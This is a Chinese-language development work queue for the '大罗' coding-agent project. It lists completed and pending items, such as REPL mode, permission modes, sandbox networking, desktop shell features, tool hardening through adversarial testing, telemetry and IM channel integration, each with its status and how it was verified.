# 大罗 · 活跃工作队列（2026-11-25 重开）

> **这是一份新账本**。旧的 1,406 行、773 条 `G*/S-*` 条目账本已**逐字节**备份为
> [`TODO-archive/2026-11-legacy-ledger.md`](TODO-archive/2026-11-legacy-ledger.md)（行号不变，`check:ledger` 仍扫它，
> 所以「总数 / 勾选数」与 `spec/agent-parity-roadmap.md` 的声明继续自洽）。旧文件不再维护——它只作为历史账本存在。
>
> 本文件是**向前看的队列**：只放「还没做 / 正在做」的能力，每项带**为什么**、**可测判据**、**成本**与**状态**。
> 完成即勾，并在同一次 commit 里写清「做了什么 + 怎么验的」；没勾 = 没做完。
>
> 纪律不变（`CLAUDE.md`）：**spec 先行且同 commit 同步**、**TDD**、`npm run check` 全绿才提交、
> `README` / `spec` 口径同步、**TODO 即更新**。

## 0. 来源与口径

- **wave-agent 调研（2026-11-25）**：同父目录的 Wave Code / CodeWave IDE —— 7 包、27 万行源码、1,099 个测试文件、
  126 份功能规格；近 30 天 513 commits / 127 个 `feat`。它做法是**把 CC 的行为逐条复刻**
  （规格里带 CC 压缩产物的二进制 offset）。
- **用户实测（2026-11-25）**：
  - **REPL（Code Mode）**：wave 最新版跟进了 CC 的 REPL；打开 `enableReplCoreTools` 后**所有核心工具都进 code mode**；
    **体验两天：省 token，也快**。
  - **mods（CC 同款）**：用户上周五已做掉，支持 **CLI / VS Code / JetBrains / 桌面端**的界面魔改；
    **不支持新建对话**——必须用户手动在任一端新建会话，再打开 `ws` 与 `sdd` 连接。
- **大罗的取舍**：不逐条复刻 CC（`CLAUDE.md` 红线）；每项都按「能力缺口是否真实 + 是否契合
  event-sourced / steps 架构」筛过。**形状不抄，语义可以学**。

## 1. 队列总览

| 编号 | 项 | 优先级 | 成本 | 状态 |
|---|---|---|---|---|
| `R-01` | REPL / Code Mode | P0 | 大 | ✅ 2026-11-26（第一版：缺省关 + 只读四件） |
| `T-01` | WebSearch 内置工具 | P0 | 小 | ✅ 2026-11-25 |
| `U-01` | TUI 拖选**看得见**、复制**静默**（刀94 修正） | P0 | 小 | ✅ 2026-11-26 |
| `P-01` | 权限档补 `plan` / `dontAsk` | P1 | 小 | ✅ 2026-11-25（`002bb329`） |
| `M-01` | 项目级个人规范 `*.local.md`（不进 git） | P1 | 极小 | ✅ 2026-11-25 |
| `M-02` | 嵌套 `AGENTS.md` 懒注入 | P1 | 中 | ✅ 2026-11-25 |
| `M-03` | 项目规范**四级加载**（Managed/User/Project/Local + rules + `@include` + 排除 + 条件规则） | P1 | 大 | ✅ 2026-12-04（`58a975ed` spec、`652fe558` 加载器、`6e22e2c3` 装配；23 条 AC 全绿；从子包启动丢仓根规范已修） |
| `S-01` | 会话级 shell 快照（rc 只初始化一次） | P1 | 中 | ✅ 2026-11-25 |
| `N-01` | 后台任务通知在**请求边界**注入 | P1 | 小-中 | ✅ 2026-11-26 |
| `P-02` | 链式命令**按段授权**（`&&` / `\|` 逐段判） | P1 | 中 | ✅ 2026-11-26 |
| `T-02` | SendUserFile（交付文件工具） | P2 | 小-中 | ✅ 2026-11-26 |
| `T-03` | PowerShell 工具（Windows 无 Git Bash） | P2 | 中 | ✅ 2026-11-26（判据注入平台；真机未验） |
| `T-04` | 工具名向单字对齐（`read_file`→`read`、`write_file`→`write`） | P2 | 小-中 | ✅ 2026-12-03 |
| `T-05` | 工具名归一（跨 harness 别名 + 大小写不敏感，留痕 `rawToolName`） | P2 | 小 | ✅ 2026-12-03 |
| `K-01` | 技能级 frontmatter | P2 | 中 | ✅ 2026-11-26（`aliases` 完整；`disallowed-tools` 声明面；`hooks` 只解析与告知） |
| `B-01` | 产物 / 宿主边界闸（宿主导入面 + 策展面闭包） | P2 | 小-中 | ✅ 2026-11-26 |
| `B-02` | 五条架构原则 + `check:principles` 闸（协议收口 / 未建清单自洽） | P1 | 小 | ✅ 2026-12-04 |
| `K-09` | 斜杠/技能面的入口收口（第六轮审查遗留） | P1 | 小-中 | ✅ 2026-12-02（`/chat` 端到端判据：真的把改写后的提示词发给模型、`/model` 原样透传；ACP 入口接上技能面与运行时，`/code-review` 改写进模型） |
| `K-08` | 桌面驱动 harness（`spec/verify.md` §3） | P1 | 中 | ✅ 2026-12-02（`desktop_verify`：Playwright `_electron` 按需加载，appPath/executablePath + click/fill/wait/text + 截图；**剥掉 `ELECTRON_RUN_AS_NODE`**（实跑踩到：子进程继承后 Electron 退化成 node、`--remote-debugging-port` 报 bad option）；真 Electron 冒烟通过） |
| `K-07` | Web 技能斜杠 + 网页驱动 harness（`spec/verify.md` §3） | P1 | 中 | ✅ 2026-12-02（服务端 `/chat` 对技能斜杠行做同一套提示词改写 ⇒ Web 输入框直接可用；`web_verify` 工具：**原生 Playwright 按需加载**，驱动 url → click/fill/wait/text → 截图 + 控制台错误，装不上回安装命令。**真浏览器冒烟已跑**：本地装 Playwright 1.65.2 + chromium，点按钮→文本变化→截图落盘→控制台错误全抓到） |
| `K-06` | 技能斜杠命令 + 插值执行器（`spec/builtin-skills.md` §2/§4） | P1 | 中 | ✅ 2026-12-02（CLI/TUI 斜杠行改写成提示词、宿主命令优先，`133be4c1`；`!`cmd`` 执行器：policy 判 allow 且全权档才 `sh -lc`，ask/deny 与低档只注记，4 条测试。CLI/server/TUI 的 run 都注入执行器（走 `dispatchPreExecute` 全链 + 会话/plan 事实），Web 斜杠由 K-07 补齐） |
| `K-05` | 内置验证闭环（`spec/verify.md`） | P1 | 中 | ✅ 2026-12-02（`verify` 正文：运行时观察优先、禁止拿测试/类型检查当验证、首跑沉淀 `.daluo/skills/verifier-*`；`run-skill-generator` 要求 driver + 干净环境启动驱动，默认不对模型可见；端类型判定纯函数（接进 verify 钩子，排除 test/dist，scripts=terminal）；AC-1..7 绿） |
| `K-04` | 内置评审闭环（`spec/code-review.md`） | P1 | 中-大 | ✅ 2026-12-02（`report_findings` 整批校验/空数组拒绝/`data.findings`；内置 `code-review` 正文 Phase 0-4 十角度 + 钩子按力度档/`--fix`/`--comment` 与 `gh`/`glab`/unknown 分段；TUI 复用工具卡折叠、Web 新增发现卡片；AC-1..10 全绿，四处测试） |
| `K-03` | 内置技能代码钩子（`spec/skill-hooks.md`） | P1 | 中 | ✅ 2026-12-02（钩子表按**注册表盖章** `trustedBundled` 只对内置生效、不信自报 `source`；纯函数 + 注入 facts、抛错不炸、`$ARGUMENTS` 逐行替换跳过命令行；托管方只读 `.git`（含 worktree/submodule）。真实用户 = `K-04` 的 `code-review` 钩子；AC-1..6 全绿） |
| `K-02` | 内置技能来源与技能声明面（`spec/builtin-skills.md`） | P1 | 中 | ✅ 2026-12-02（`BundledSkillProvider` 随包正文、注册在最后；`disable-model-invocation`；`allowed-tools` → `PermissionRule` 注入 policy（CLI 会话级 / server 按 `log.state.sessionId` 分桶）；`!`cmd`` 与 `${DALUO_SKILL_DIR}` 文本层；AC-1..10 全绿，两轮 Claude Code 对抗审查修掉 2 P0（桶键错位、桶无回收）+ 结构门误报） |
| `W-01` | `rewind` 的 checkpoint 语义对照 | P2 | 中 | ✅ 2026-11-26（结论：**不用改**，已补实测判据） |
| `D-01` | spec 模板：用户故事 + 编号验收场景（可机检） | P2 | 小 | ✅ 2026-11-26 |
| `D-02` | spec 验收场景改成 **GWT（假设/当/则）** + 模板补「独立测试/边界情况/非目标」 | P1 | 中 | ✅ 2026-11-27（闸加第 4 条判据；**一次性改完 11 份 spec 的 75 条 AC**；红证 EXIT=1 并点名行号） |
| `X-01` | 工具结果 `data` 结构化 + 渲染器 | P2 | 中-大 | ✅ 2026-11-26（契约字段 + 3 工具 + TUI 摘要行）；web 已接 2026-11-29（`buildThread` 带 `data`+`摘要`，工具行显示；`数据摘要` 移到内核单点，CLI 只转出） |
| `X-02` | 多协议传输 | P2 | 中 | ✅ 2026-11-26（**Anthropic Messages** 翻译层；OpenAI Responses 未做）；未连真端点 |
| `X-03` | 插件 mods（声明式状态带） | P3 | 大 | ✅ 2026-11-26（第一版：`<configHome>/mods` + `node:vm` 沙箱 + `Box`/`Text` 状态带；**只 CJS、只同步、只加载时一次**） |
| `X-04` | `/subtask`：把当前对话派给后台 fork | P3 | 中 | ✅ 2026-11-26（起/列/停三形态；仅 CLI 面；无 e2e） |
| `U-02` | TUI 选中**对齐 CC**（产品层可复刻） | P1 | 大 | ✅ 2026-11-26（阶段 1 六项 + 阶段 2 折行位图 + **双击后拖按词**；B 方案单元格渲染按触发条件不做） |
| `U-14` | TUI **默认内联渲染**（刀95：普通屏 + 历史进 scrollback + 自上而下） | P0 | 中 | ✅ 2026-11-27（切分 10 条 + 真 pty e2e 3 条；`--fullscreen` 保留） |
| `U-03` | POPO 通道**跨进程单例**（一条消息只回一次） | P0 | 中 | ✅ 2026-11-26（实例锁 + 让路状态 + 有界重试；`spec/popo-channel.md`） |
| `U-04` | `serve` SIGTERM 后不退：加收尾兜底 | P1 | 小 | ✅ 2026-11-26（**根因未定位**；四次复现都没出，已加 unref 兜底 + 卡住时点名句柄） |
| `U-05` | `grep` 三种输出模式 + 上下文 + `multiline` + `offset`（对齐 CC） | P1 | 中 | ✅ 2026-11-26（**三轮 Claude Code 对抗审查**，共挖出 14 个真缺陷；详见 `spec/grep-glob.md`） |
| `U-06` | 沙箱封了 `~/.npm` ⇒ npm 系验证全废 + 禁网下 npm 挂 70s | P0 | 小 | ✅ 2026-11-27（真机对照实验挖出来的；缓存目录白名单 + 沙箱内 npm 离线旋钮） |
| `U-07` | 小改动豁免独立验证（`verify_work` 占 75% 墙钟） | P0 | 中 | ✅ 2026-11-27（单文件 ≤20 行 + 跑过验证 ⇒ 不另起验证者；T6 152.3s→**60.7s**） |
| `U-08` | 沙箱放行出网（`npm install` 可用） | P1 | 小 | ✅ 2026-11-27（`DALUO_SANDBOX_NETWORK=1`；缺省仍禁网，文件边界不松） |
| `U-09` | 工具能力对照台（`npm run bench:tools`） | P1 | 中 | ✅ 2026-11-27（5 道真题 × daluo/claude，锚点判定；首次读数两边 5/5、28.8s） |
| `U-31` | `U-30` 留下的 4 条遗留 + `fsync` 开关 + 顺带挖出 2 条（清账非原子、闸的 `--fault` 依赖 git） | P0 | 中 | ✅ 2026-11-27（**6 条全修**；`DALUO_FSYNC` 旋钮已登记；**两轮对抗**：第二轮推翻了我「变异 5/5 全红」的结论，补强后 **8/8 红**） |
| `U-30` | 其余 14 工具**跨工具契约**核查（glob→read、grep 行号→offset、git_commit 归属…） | P0 | 中 | ✅ 2026-11-27（2 P0：**基准各说各的**——`glob` 输出 / `git_commit` 归属；新增共享 `解析路径` + 5 个工具 `cwdScoped`；变异 4/4 红） |
| `U-29` | 四核心工具（`read`/`write`/`edit`/`bash`）**全量回归型**对抗 | P0 | 中 | ✅ 2026-11-27（回归 **27/27 无退步**；新面：**跨工具契约 5 条冲突，含 P0 `write` 无编码概念**） |
| `U-28` | **对抗审查台账闸**：改了大模块就必须请敌对视角（不再靠我记得） | P0 | 中 | ✅ 2026-11-27（`check:adversarial-log` 进 `check` 链 + `adversarial:prompt`；14 条判据、变异 6/6 红、棘轮 24→25） |
| `U-27` | U-26 那批修复的**对抗性复审**（用户问「修完有跑对抗吗」⇒ 没有，补跑） | P0 | 小 | ✅ 2026-11-27（抓到 **1 条我自己引入的回归** + 2 条 P1；补 5 处「改坏不红」判据） |
| `U-26` | 清「已知未修」清单：便宜的真缺陷补修 + 过期记录改正 + 重的写明理由 | P1 | 小 | ✅ 2026-11-27（修 6 条·变异 6/6 红；改正 1 条**已成假话**的记录；重活 4 条给了不修理由） |
| `U-25` | 真机验收正式入闸（`check:verify-tools`，20 条行为判据进 `check` 链） | P1 | 小 | ✅ 2026-11-27（四码分档 0/1/2 + 故障注入 + 注册进闸注册表；棘轮 23→24） |
| `U-24` | **真机验收**：拿本仓当靶子逐条复验这轮修的缺陷 | P1 | 小 | ✅ 2026-11-27（26 条全过 + `bench:tools` 5/5；**又抓出 1 条双前缀**） |
| `U-23` | 批测补出的 **1 条 P0 + 5 条 P1**（收口时补的 Claude Code 敌对视角） | P0 | 中 | ✅ 2026-11-27（`task_stop` 跨会话 · `session_read` 缺省只读一条 · `glob` 兜底分叉 · `repo_graph` 叶节点假象 · 钩子归因两头错） |
| `U-21` | 会话面与界面请求面四件套（`session_read`/`session_search`/`open_file`/`send_file`） | P2 | 小 | ✅ 2026-11-27（**探下来无真缺陷**——软链逃逸已拦、路径穿越已拒；补 4 条防回归判据） |
| `U-19` | `repo_graph` 对抗性测试（16 次真调用） | P1 | 小 | ✅ 2026-11-27（2 类：路径归一化缺失（`./`/绝对/尾斜杠/重斜杠全查不到）· `max_nodes` 静默回落） |
| `U-18` | 薄覆盖四件套对抗测试（`monitor`/`notify`/`task_stop`/`worktree`，各 1–2 次真调用） | P1 | 中 | ✅ 2026-11-27（7 条：monitor 静默截断 · notify 截断不告知 · task_stop ID 不一致且失败是 success · worktree 端 argv） |
| `U-17` | `web_fetch` 对抗性测试（网络面） | P1 | 小 | ✅ 2026-11-27（安全面扎实；2 条：错误正文被丢 · 无声明的二进制被当文本） |
| `U-16` | `git_commit` 对抗性测试（**唯一写 git 历史的工具**） | P1 | 小 | ✅ 2026-11-27（授权面稳定；挖到 1 类：错误消息带裸 argv、钩子静默失败只说 exit code） |
| `U-15` | `glob` 对抗性测试（错误归因 + 默认排除说破） | P1 | 小 | ✅ 2026-11-27（2 条：裸 rg argv 端给模型 · 默认排除静默清空结果） |
| `U-13` | `write` 对抗性测试（**整份覆盖，写坏一次就少一份文件**） | P1 | 小 | ✅ 2026-11-27（3 条 P1：悬空软链被换掉 · 444 只读被静默覆盖 · 权限位被 umask 掩） |
| `U-12` | `read` 对抗性测试（**重内容不一致最难发现**） | P1 | 中 | ✅ 2026-11-27（两轮：挖出续读拼接**每段丢一个换行**；契约改成逐字节切片） |
| `U-11` | `edit` / `multiedit` 对抗性测试（**写错文件比读错更伤**） | P0 | 大 | ✅ 2026-11-27（两轮挖出 **3 P0 + 5 P1 + 1 P2 = 9 条**；含「静默删行」「`$&` 被展开」「GBK 变乱码」） |
| `U-10` | `bash` 工具对抗性测试（18 工具里用得最多的那个） | P0 | 大 | ✅ 2026-11-27（**四轮 Claude Code 真跑对抗，共 20+ 条缺陷**；已修 18 条、每条判据能红；余 6 条入册） |
| `D-02` | 桌面端壳（Electron，无端口载体） | P0 | 中 | ✅ 2026-11-27（`app://daluo` 重写成 loopback 交给 `createDaluoFetch`；真窗口冒烟 + unsigned `.app`） |
| `D-03` | 桌面独有项：原生目录选择器 / 启动页 / 图标 | P1 | 中 | ✅ 2026-11-27（preload 最小桥 + IPC 发送方校验；启动页；icns 入包；dev/打包态冒烟） |
| `D-04` | 桌面壳三件基本功：窗口状态记忆（含**换显示器收敛**）· 中文应用菜单 · 关窗口前确认 | P1 | 中 | ✅ 2026-11-27（三个纯函数 + 薄接线；20 条判据；**真机冒烟**：菜单 4 项、窗口状态写盘并回读） |
| `D-05` | **POPO 实例锁的互斥窗口**（4 进程抢锁 2 个拿到） | P0 | 小 | ✅ 2026-11-27（抢锁改成「写完整内容 + `link`」：锁名一出现即完整内容，空锁窗口消失；**两条确定性判据 + 忠实变异变红**。⚠️ 原 double-hold **未能复现**：8×8 压测新旧都稳、4 进程判据连跑 10 次全过 —— 修的是机制上的窗口，见 `spec/popo-channel.md` 演进节） |
| `D-06` | TUI 状态栏「分支段带改动数」判据红 | P2 | 小 | ✅ 2026-11-27（**真因是我自己**：`D-04` 里把 `收孤儿` 改成「没变化就不写账本」之后，cwd 里不再留下 `.daluo/`，而那条判据原本靠这个副作用当「未提交产物」⇒ 改成显式造未跟踪文件。**上次「干净 HEAD 也复现」的结论是错的**——独立工作树里 `@daluo/core` 经 node_modules 软链指回主仓，跑的是改过的代码） |
| `D-07` | 测试清理撞 `ENOTEMPTY`（一类） | P2 | 中 | ✅ 2026-11-27 收口（`D-07b` 已建共享 helper + 闸；**其余 348 处不起子进程的 `rm` 按决定不改** —— 它们不会被中途写入，加限制只是噪音） |
| `D-08` | 第 1 轮桌面接壤：托盘常驻 · 原生通知 · Dock 徽标 · 单实例可见化 | P1 | 中 | ✅ 2026-11-27（`attention.ts` + `close-policy.ts` 纯判定 14 条判据；关窗=隐藏 + `activate` 叫回；**真机冒烟**：`托盘 true` / `托盘标题 大罗` / `现场样本 {0,0,0}` 取数管道通。⚠️ 通知实际弹出与徽标数字渲染**未真机验证**。**该提交的轮询最初是坏的**（内部请求没带 Host ⇒ 全 403 ⇒ 现场恒 0），做完 D-09 时才发现并修，见 D-09） |
| `D-09` | 第 2 轮桌面接壤：最近项目 + 项目切换 + 窗口标题（**多窗口推迟**） | P2 | 中 | ✅ 2026-11-27（`projects.ts` 8 条判据；`内部请求()` 修好 D-08 的 **403 静默失败**，4 条判据；**真机冒烟**：`接口状态 200×4`、`窗口标题 daluo — 大罗`、`最近项目 ['…/daluo']`） |
| `D-10` | 第 3 轮桌面接壤：拖入拿真实路径 + 路径闸 + 快捷键表（Finder 显示复用 `/open-external`；i18n 明确不做） | P2 | 中 | ✅ 2026-11-27（`file-ops.ts` 10 条 + `dropPaths.ts` 9 条 + 桥 4 条判据；**真机冒烟**：`桥_拖入路径/pathForFile` 都是 function、接口 200×4） |
| `D-11` | 桌面分发链路：签名（hardened runtime + 嵌套 helper）→ 公证 → DMG | — | — | ⛔ **退役**（用户 2026-11-27 决定走网络安装、不买证书；本机 `find-identity` 实测 0 个身份）。前置条件写进 `spec/web-desktop-shell.md` 的 Out of Scope |
| `D-12` | 桌面自动更新（electron-updater / Squirrel） | — | — | ⛔ **退役**（macOS 要求更新包与当前应用同一签名身份，而上一条已退役） |
| `U-32` | **桌面壳对抗审查**（全新代码、零独立审查；导航锁/IPC 校验/路径闸/preload 面） | P0 | 中 | ✅ 2026-11-27（**3 P1 + 8 P2** 已修；新增**接线门** `check:desktop-wiring`（12 组接线点 + 5 条一票否决）；变异 **7/7 红**） |
| `D-13` | `spec/web-desktop.md` 对齐清单**事实收口** + 一条防漂闸 | P1 | 中 | ✅ 2026-11-27（**50 行逐条核对重写**：29 端点 + 13 组件全在；闸 `check:desktop-parity` 进链，棘轮 26 → 27；判据 7 条） |
| `D-07b` | 工程债：共享清理 helper 收 `ENOTEMPTY` 一类 | P2 | 中 | ✅ 2026-11-27（helper `test/support/cleanup.ts` + **72 个高风险文件统一补重试**；闸 `check:test-cleanup`（棘轮 27 → 28）；判据 12 条） |
| `D-14` | 桌面产品深度：**交付物行**（只做「交付」，改动已由 `TurnChangesCard` 覆盖） | P2 | 中 | ✅ 2026-11-27（`deliverables.ts` 派生 + `DeliverablesRow.tsx` 渲染；派生 6 条 + **渲染 3 条**判据；变异 7/7 红） |
| `D-15` | 网络安装的**下载/更新面**（不买证书前提下） | P2 | 小 | ⛔ **阻塞在渠道决策**（不是排期）：需用户定 ①安装包放哪里 ②清单从哪里取 ③内网是否要认证。**形态已定**（JSON 清单 / 三段版本比较 / 只在点击时查 / 只提示不自动执行 / https + 域名白名单 / 缺 sha256 视作不可下载），见 spec 决策 22 |
| `D-16` | **A 定时提醒**：到点**只提醒、不自动跑** | P1 | 中 | ✅ 2026-11-27（核心 6 + 端点 4 + 文案 4 + **横幅渲染 3** 条判据；§重 7/7 红；**「不许有执行按钮」也有判据**） |
| `D-17` | **B 历史分页 + 滚动恢复**：读位存**服务端**（跨载体跟着走） | P1 | 中 | ✅ 2026-11-27（`read-positions.ts` 6 条 + `/read-position` 端点 4 条 + `readPosition.ts` 5 条判据；非 JSON 400 全覆盖；真起 server 验落盘） |
| `D-18` | **C 多窗口**：每窗口**一份独立 host** | P1 | 大 | ✅ 2026-11-28 **技术债清完**：任务/子代理按 host 隔离 · 分区编号借还 + `clearStorageData` 回收 · **通知也按 host 收窄**（同会话名也不会串）；真机 **21 条断言** |
| `D-19` | **D 远程 SSH/WSL**：远端跑完整 daluo server、本地只是客户端 | P1 | 大 | ✅ 2026-11-28 全部完成（隧道 + `/auth` + 清单菜单 + 端口自挑 + 权限校验 + 自检命令 + **真机端到端**：真 ssh 隧道读到 `/tmp/remote-proj`、桌面窗口标题 `remote-proj — 大罗`、错 token/错端口各自 fail loud）。**WSL 见 `D-21`** |
| `D-20` | **引导输入当场校验**：粘错栏要当场说、不许保存后等 `serve` 报错 | P2 | 小 | ✅ 2026-11-28（用户真机现场：API Key 被粘进「API 地址」栏，直到 serve 才炸「非法值 DALUO_LLM_BASE_URL」；`onboarding-input.ts` 5 条 + 交互层 1 条判据；**红证 5/5**） |
| `D-21` | **Windows 支持**（用户 2026-11-28 立项） | P1 | 大 | ⚙️ 第二刀完成：**Windows 包组装**（`win-pack.ts`：改名 `大罗.exe` / 清 `default_app.asar` / 放 `ui-web` / 差异说明随产物 / 缺 exe 不留半包 / 防手滑拒覆盖）；用**伪造 electron dist 真跑** 4 条判据、红证 5/5。**第三刀（2026-12-06）**：Windows 真机跑通 `--pack --target=win` 与 NSIS 安装包（含覆盖安装）；**托盘在 Windows 上真建出来**（`tray.ts` 三处平台判定 + `[AC-75]` 6 条 + 接线门 2 个点；截屏逐像素 diff 证明通知区多了那个 16×16 图标，**不需要单独 `.ico`**）；顺带修好冒烟脚本在 Windows 上的三处阻塞（`runNpm` / `electron.exe` / 不 `detached`）。**剩**：Linux（未表态） |
| `D-22` | **评估：能否基于 OpenClaudeDesktop 重做桌面端** | P2 | 小 | ⛔ **否决**（2026-11-28 核查）：它是**把官方 Claude Desktop 的组件切出来重组**（`app/src/generated` 103MB / 4651 文件），MIT 只覆盖作者自己的胶水；再分发他人闭源应用的前端不是「参考实现」。且架构对不上（见章节） |
| `D-23` | 参照 Claude Desktop 调整 Web：**工具行合并摘要** | P2 | 小 | ✅ 2026-11-28（`toolSummary.ts` 6 条 + 渲染 3 条判据；**红证 4/4**）。**未做**：右栏 Environment 卡（重排）、`Commit changes`（要端点+确认语义）、Context 折叠面板 |
| `D-24` | 界面向参照设计靠拢 | P1 | 中 | ✅ 2026-11-28 **收尾完成**（对抗审查 `U-33` 的 P1/P2 全部处理）：暖灰阶配色 · 气泡/工具行 · 系统纠正条 `[AC-61]` · 顶栏接线 `[AC-62]` · `POST /sessions` `[AC-63]` · 文档阅读器 `[AC-59]` · 提交提议卡 `[AC-60]`；**P1-1** 中断态改每调用判定 `[AC-64]`（真渲染 3 + 真 server 1，红证 2/2）· **P1-2** 空会话失败复用重试 `[AC-65]`（接线 4 条，红证 1/1）· **「思考中」** 改正文内一行淡字 + 流式并块 `[AC-66][AC-69]`（真机 `--shot-run` 两态 y=271/h=20 相同，21 条断言）· **终止态** `run/aborted` `[AC-67]`（事件+冻结名单 48→49+spec；真 server 关闭判据，红证 2/2）· **配色归一** `[AC-68]`（组件规则零硬编码 hex；4 条扫描判据，红证 1/1）。**补**：「收尾中」`[AC-70]`（正文已落、只剩收尾步骤时不再写「思考中」；3 条渲染判据，红证 1/1）。**未复现 + 加固（2026-11-28）**：空工作区启动时 `desktop:smoke` 曾卡在取状态；之后用真实 HOME、临时 HOME 两种条件各跑一次 **均通过（健康 200）**，旧现象无法复现（可疑因素：当时残留的 8–9 个冒烟 Electron 进程 + 并发 `check`，未证实）。已加 `--clean-workspace` 回归通道、90s 超时整组收进程、失败时回打最后 30 行输出。右栏 Environment 卡与 `Commit changes` 仍属未做（已排进下一目标）。交接见 `.scratch/d-24-handover.md` |
| `D-25` | **D-24 之后的产品面**：Environment 卡 / 工具行折叠 / Commit changes / 收尾 phase | P1 | 中 | ⚙️ 进行中：**Environment 卡已完成 2026-11-28**（只读 `/workspaces`+`/git`，无假 Save，读不到不编路径；6 条判据，红证 1/1）；EnvBar 不收缩（用户未选）。**工具行默认折叠已完成**（只藏已完成，进行中/失败/中断强制可见；摘要统计全部 + `+N −M`；6 条判据，红证 1/1）。**Commit changes 已完成 2026-11-28**（`commitGitPaths` 只 `add -A -- 显式路径`、信息必填、不 push；`POST /git/commit` 真仓 3 条判据 + UI 6 条；路径门红证 1/1）。**「收尾中」已升级为服务端 phase**（`D-24` 第十五刀：runner `onPhase('post')` → `ToolActivity.markPost` → `GET /running.phase`；页面 phase 优先、启发式兜底；5 条判据，红证 1/1）。**本行全部完成** |
| `D-26` | **可观测性：OTel → Langfuse Cloud**（默认关闭，`D-26`） | P1 | 中 | ✅ 2026-11-29（无依赖 OTLP/HTTP JSON：`telemetry/otlp.ts`；run=一条 trace、LLM=generation（TTFT/usage/finish/错误/重试计数 + **每次尝试一个子 span**）、工具=tool；**CLI/TUI 与 server 同一套**；标准 OTLP 头/端点同源；默认**不上传正文**（显式 `captureContent` 才带 prompt/回复，截断 16k；已接 `setInput/setOutput`）、失败静默；桌面端配置入口 `<configHome>/telemetry.json`，env 优先。判据：配置 3 + 导出 4 + LlmClient 5 + 真 server 2（含只靠配置文件启用）；红证见 commit）。**v4 兼容**：OTLP + `x-langfuse-ingestion-version: 4`；trace 级属性传播到每个 span；root/generation/tool 带 `gen_ai.operation.name`（AC-6）。**未验**：真实 Langfuse Cloud 的 v4 看板（合成 trace HTTP 200 / validKey 已验；用户项目 keys 已按用户提供配置） |
| `U-22` | 皮肤设置分区整页白掉（渲染期未声明状态） | P0 | 小 | ✅ 2026-11-27（补 `useState` + 假 React 渲染判据，红证 `提示 is not defined`；`postmortem/0015`） |
| `U-20` | 沙箱出网默认放行（`DALUO_SANDBOX_NETWORK=0` 关闭） | P0 | 小 | ✅ 2026-11-27（解析纯函数 + 三后端翻默认；真机 curl 200 / `=0` 000；文件边界不变） |
| `W-02` | **workflow 编排簇审查修复**（①原型污染 ②读日志崩溃 ③barrier 口径 ④子日志撞名 ⑤tools 静默 ⑥证据门空日志） | P0 | 中 | ✅ 2026-11-29：**①⑤⑥**（同一条失败链：node 从结果表消失 → 零工具空跑 → 空跑判成功）+ **④**（文件名对原 id 单射 + 全篇会话归属）+ **②**（工具层统一兜底 + 注册表读失败/残行修复）+ **③**（barrier 定案 + 回显码点序）。三轮对抗审查 `W-02-2/3/4`；判据见章节。 |
| `W-03` | **daluo 改造总清单 S1–S14**（来自 `/Users/zhangzhi/Downloads/daluo-改造总清单.md`） | P0 | 大 | ✅ 2026-11-29 全部完成：S1（写前 CAS）、S2/S4/S6/S9（已核实）、S3（声明面）、S5（并发）、S7（写集边）、S8（重试/中断）、S10（report 结构化）、S11（unverified）、S12（waves）、S13（断点续跑）、S14（deps 契约）；对抗见章节 |

| `V-01` | 压缩摘要给出被折叠事件的 **seq 区间**（回读已有，补直达） | P0 | 小 | ✅ 2026-11-29（AC-1..10；7 项真变异全红） |
| `V-02` | 环境感知补一项：上下文压力阈值提示（60/80/90 档） | P0 | 小 | ✅ 2026-11-29（AC-1..8；10 项真变异全红） |
| `V-03` | provider 广度：Ollama / DashScope / Gemini（量完：全走兼容面，不新增协议） | P1 | 中 | ✅ 2026-11-29（本机端点免 key + 配置/引导/文档同步；7 变异全红） |
| `V-04` | MCP 客户端补三项：无状态 HTTP / runtime headers / per-tool annotations（`list_changed` 与冻结冲突、progress 缺通道） | P1 | 小 | ✅ 2026-11-29（AC-1..4；9 项真变异全红） |
| `V-05` | 渠道抽象（IM 前置）：POPO 抽成 Channel 接口 | P1 | 中 | ✅ 2026-11-29（契约包 + 假渠道 e2e + POPO 发送面真接线；10 变异全红） |
| `V-06` | 云端形态决策（云端前置）：远端 server vs 远端 workspace | P1 | 小 | ✅ 2026-11-29（选 A；三前置定死；对抗 P1×7 已收口，客户端缺陷转 `V-09`） |
| `V-07` | 工具组按需激活（meta-tool） | P2 | 中 | ✅ 2026-11-29（`tools/activated` 事件 + load_tools；P0 子会话校验错配已修；7 变异全红） |
| `V-08` | 文档检索最小面（RAG 前置） | P2 | 大 | ✅ 2026-11-29（`spec/doc-retrieval.md` AC-1..16；扫描/预算/纳秒指纹/坏索引回落/`path` 目录前缀；17 条测试） |
| `V-09` | 远端客户端本地路径缺陷（拖拽 / 选目录 / Finder / 最近项目） | P1 | 中 | ✅ 2026-11-29（窗口远端标记 + 四处 fail-closed；8 变异全红） |
| `L-01` | IM 渠道接入：飞书 / 钉钉 / 企微 | P2 | 大 | ✅ **首片真机跑通（2026-11-30，私聊）**：`packages/plugin-feishu-channel` 全部落地（配置/id 口径、拍平载荷 + `post` 富文本映射、群触发闸、一键一文件绑定、`/chat` 桥与拒绝/审批/失败回投、发送面、`apply` 入口与状态页/计数，56 条测试）；产品进程经 `plugins.ts` 装配、`/plugins` active、长连接就绪；真机私聊多轮（答出 AB12）且绑定复用同一会话。见 `spec/im-channels.md` 真机验收记录与 `postmortem/0016`。**未验**：群聊（需把机器人加进群 + `mention` 档）、审批回投真机形态。**已知边界**：客户端超时未区分/不调 `/interrupt`、失败响应不带 logFile、`大罗客户端` 不校验 baseUrl、多进程无实例锁 |
| `L-02` | 云端执行后端：容器 / 云沙箱 | P2 | 大 | ⏳ 排在 V 批之后 |
| `L-03` | 多租户服务（重开 `G9-43`） | P3 | 大 | ⏳ 排在 V 批之后 |
| `L-04` | MCP / Skill Hub | P3 | 中-大 | ⏳ 排在 V 批之后 |
| `C-01` | 代码整理：`grep-glob.ts` 的 `nodeGrep` 兜底抽 `grep-fallback.ts`（可选，按职责分层，非按行数） | P3 | 小 | ⬜ 待定（见下方详情） |
